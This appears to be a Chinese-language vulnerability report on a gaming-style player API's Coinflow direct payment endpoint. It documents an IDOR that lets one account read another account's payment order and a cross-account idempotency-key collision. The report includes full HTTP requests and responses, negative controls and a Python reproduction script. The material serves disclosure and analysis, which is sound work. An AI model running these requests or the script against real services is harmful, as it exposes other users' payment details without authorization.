# Coinflow direct 支付单跨账号越权（status IDOR + idempotency_key 全局碰撞）

目标形态：自研玩家端 API，路径前缀 `/api/v1/`，Coinflow direct（第三方支付直连）通道，
cashier 引导接口 `/api/v1/cashier/bootstrap/` 返回 `playerId` / `merchantId`。
鉴权：Cookie `sessionid` + `csrftoken`；写请求需 `X-CSRFToken` 头与
`Origin/Referer: https://<host>`。

## 0. 前置条件

- 两个自助注册的钱包玩家账号（phantom 签名登录），均已完成邮箱验证 / KYC L1。
  A = 受害者账号，B = 攻击者账号，两者 playerId 不同、merchantId 相同。
- 攻击者需先获知受害者的 `session_id` 或 `idempotency_key`（均为 UUID/随机串，**不可枚举**）。
- 本漏洞只读，不产生写面。

## 1. 确认身份（可选基线）

```
GET https://<host>/api/v1/cashier/bootstrap/
Cookie: sessionid=<A 的会话>; csrftoken=<A 的 csrf>

200 {"playerId":"<playerA>","merchantId":"<merchant>"}
```

## 2. A 创建一笔 direct 支付单

```
POST https://<host>/api/v1/payments/coinflow/direct/
Cookie: sessionid=<A 的会话>; csrftoken=<A 的 csrf>
X-CSRFToken: <A 的 csrf>
Origin: https://<host>
Content-Type: application/json

{"method":"cashapp","amount":10,"idempotency_key":"<A 的唯一串>"}
```

```
201 {"status":"pending",
     "method":"cashapp",
     "payment_id":"<payment_id>",
     "session_id":"<S>",
     "link":"https://cash.app/launch/lightning/lnbc..."}
```

## 3. B 越权读取 A 的支付单（IDOR，无 owner 校验）

```
GET https://<host>/api/v1/payments/coinflow/direct/<S>/status/
Cookie: sessionid=<B 的会话>; csrftoken=<B 的 csrf>
```

```
200 {"status":"pending",
     "method":"cashapp",
     "payment_id":"<payment_id>",     # 与 A 建单返回一致
     "transaction_id":"...",
     "link":"https://cash.app/launch/lightning/lnbc...",
     "session_id":"<S>"}
```

判据：B 从未创建该单，却拿到与 A 建单响应完全一致的 `payment_id` / `link` / `transaction_id`。

## 4. idempotency_key 全局（merchant 级）碰撞

```
POST https://<host>/api/v1/payments/coinflow/direct/
Cookie: sessionid=<B 的会话>; csrftoken=<B 的 csrf>
X-CSRFToken: <B 的 csrf>
Origin: https://<host>
Content-Type: application/json

{"method":"cashapp","amount":10,"idempotency_key":"<A 的唯一串>"}
```

```
201 {"payment_id":"<payment_id>",     # 与 A 同一笔
     "session_id":"<S>",              # 与 A 同一 session
     "link":"https://cash.app/launch/lightning/lnbc..."}
```

把 `amount` 改成 1000 或 `method` 改成 `wire` 重放，仍返回该原单 → 去重键的作用域是
merchant 级、且命中优先于业务参数；即 key 不是 per-player 命名空间。

## 5. 阴性对照 / 边界

```
GET /api/v1/payments/coinflow/direct/<S>/status/           （无 Cookie）
→ 403 {"detail":"Authentication credentials were not provided."}
```

```
POST /api/v1/payments/coinflow/direct/<S>/status/  {"status":"completed"}
（B 的 Cookie，附 X-HTTP-Method-Override: PATCH）
→ 405 {"detail":"Method "POST" not allowed."}   Allow: GET, HEAD, OPTIONS
```

结论：接口要求登录（非匿名暴露），status 端点只读、状态由存款 webhook 驱动，
客户端无法伪造 completed，因此**不能借此注入余额或篡改订单状态**；
本发现仅为跨账号支付订单信息泄露 + 幂等键跨账号复用（撞单）缺陷。

## 6. 最小复现脚本（python3 + requests，双 cookie 文件）

```python
import json, requests

HOST = "https://<host>"
UA   = "<UA>"

def sess(cookies_txt):
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Origin": HOST, "Referer": HOST + "/"})
    for line in open(cookies_txt):
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        p = line.split("\t")
        if len(p) >= 7:
            s.cookies.set(p[5], p[6], domain=p[0])
    s.headers["X-CSRFToken"] = s.cookies.get("csrftoken", "")
    return s

a, b = sess("cookies_A.txt"), sess("cookies_B.txt")

# A 建单
order = a.post(HOST + "/api/v1/payments/coinflow/direct/",
               json={"method": "cashapp", "amount": 10,
                     "idempotency_key": "probe-<random>"},
               timeout=20).json()
sid, key = order["session_id"], "probe-<random>"

# B 越权读
r1 = b.get(f"{HOST}/api/v1/payments/coinflow/direct/{sid}/status/", timeout=20)
print(r1.status_code, r1.text)          # 200 + A 的 payment_id 即中

# B 撞幂等键
r2 = b.post(HOST + "/api/v1/payments/coinflow/direct/",
            json={"method": "cashapp", "amount": 10, "idempotency_key": key},
            timeout=20)
print(r2.status_code, r2.text)          # 201 + 同一 payment_id/session_id 即中
```

## 7. 为什么值得记

- 同类「第三方支付 direct 通道」实现里，`status` 常按 session_id 直接查表而不校验
  `order.player_id == request.user.player_id`，是一个稳定的判定点。
- `idempotency_key` 做成全局唯一（DB unique index 只带 key、不带 player/merchant 维度）
  会导致跨账号撞单：新单被静默"合并"到他人订单，业务侧以为下单成功。
- 但其危害上限仅到信息泄露/订单混淆；要升级为资金面问题必须另有写侧缺陷
  （本项目未找到，status 为 405 只读）。
